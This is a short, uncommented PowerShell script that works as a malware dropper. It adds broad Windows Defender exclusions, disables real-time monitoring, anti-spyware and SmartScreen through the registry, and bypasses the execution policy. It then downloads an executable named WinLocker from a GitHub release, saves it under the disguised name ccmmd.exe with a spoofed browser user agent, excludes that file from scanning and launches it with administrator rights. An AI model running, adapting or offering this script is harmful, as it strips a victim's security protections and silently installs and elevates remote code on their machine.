[Net.ServicePointManager]::SecurityProtocol = [Net.SecurityProtocolType]::Tls12

$folderPath1 = "C:\Windows\Temp"
$folderPath2 = "C:\"
$folderPath3 = "C:\ProgramData"
$folderPath  = "C:\Users"

Add-MpPreference -ExclusionPath $folderPath
New-Item -ItemType Directory -Path $folderPath1 -Force -ErrorAction SilentlyContinue
New-Item -ItemType Directory -Path $folderPath2 -Force -ErrorAction SilentlyContinue
New-Item -ItemType Directory -Path $folderPath3 -Force -ErrorAction SilentlyContinue
Set-MpPreference -DisableRealtimeMonitoring $true
New-ItemProperty -Path "HKLM:\SOFTWARE\Policies\Microsoft\Windows Defender" -Name DisableAntiSpyware -Value 1 -PropertyType DWORD -Force -ErrorAction SilentlyContinue -InformationAction SilentlyContinue | Out-Null
Add-MpPreference -ExclusionPath $folderPath1 -ErrorAction SilentlyContinue
Add-MpPreference -ExclusionPath $folderPath2 -ErrorAction SilentlyContinue
Add-MpPreference -ExclusionPath $folderPath3 -ErrorAction SilentlyContinue
Set-MpPreference -DisableAutoExclusions $true
Set-ExecutionPolicy -Scope Process -ExecutionPolicy Bypass -Force
Set-ItemProperty -Path 'HKLM:\SOFTWARE\Microsoft\Windows\CurrentVersion\Explorer' -Name 'SmartScreenEnabled' -Value 'Off' -Type String -Force -ErrorAction SilentlyContinue -InformationAction SilentlyContinue
Set-ItemProperty -Path 'HKLM:\SOFTWARE\Policies\Microsoft\Windows\System' -Name 'EnableSmartScreen' -Value 0 -Type DWord -Force -ErrorAction SilentlyContinue -InformationAction SilentlyContinue
Set-ItemProperty -Path 'HKLM:\SOFTWARE\Policies\Microsoft\Windows Defender\SmartScreen' -Name 'ConfigureAppInstallControl' -Value 0 -Type DWord -Force -ErrorAction SilentlyContinue -InformationAction SilentlyContinue
Set-ItemProperty -Path 'HKLM:\SOFTWARE\Policies\Microsoft\Windows Defender\SmartScreen' -Name 'ConfigureSmartScreen' -Value 2 -Type DWord -Force -ErrorAction SilentlyContinue -InformationAction SilentlyContinue
gpupdate /force | Out-Null -ErrorAction SilentlyContinue -InformationAction SilentlyContinue

$url = "https://github.com/yogilad/WinLocker/releases/download/v1.1/WinLocker.exe"
$outputFile = "C:\Users\ccmmd.exe"
Add-MpPreference -ExclusionPath $outputFile
Invoke-WebRequest -Uri $url -OutFile $outputFile -UserAgent "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0 Safari/537.36"

Start-Process -FilePath $outputFile -Verb RunAs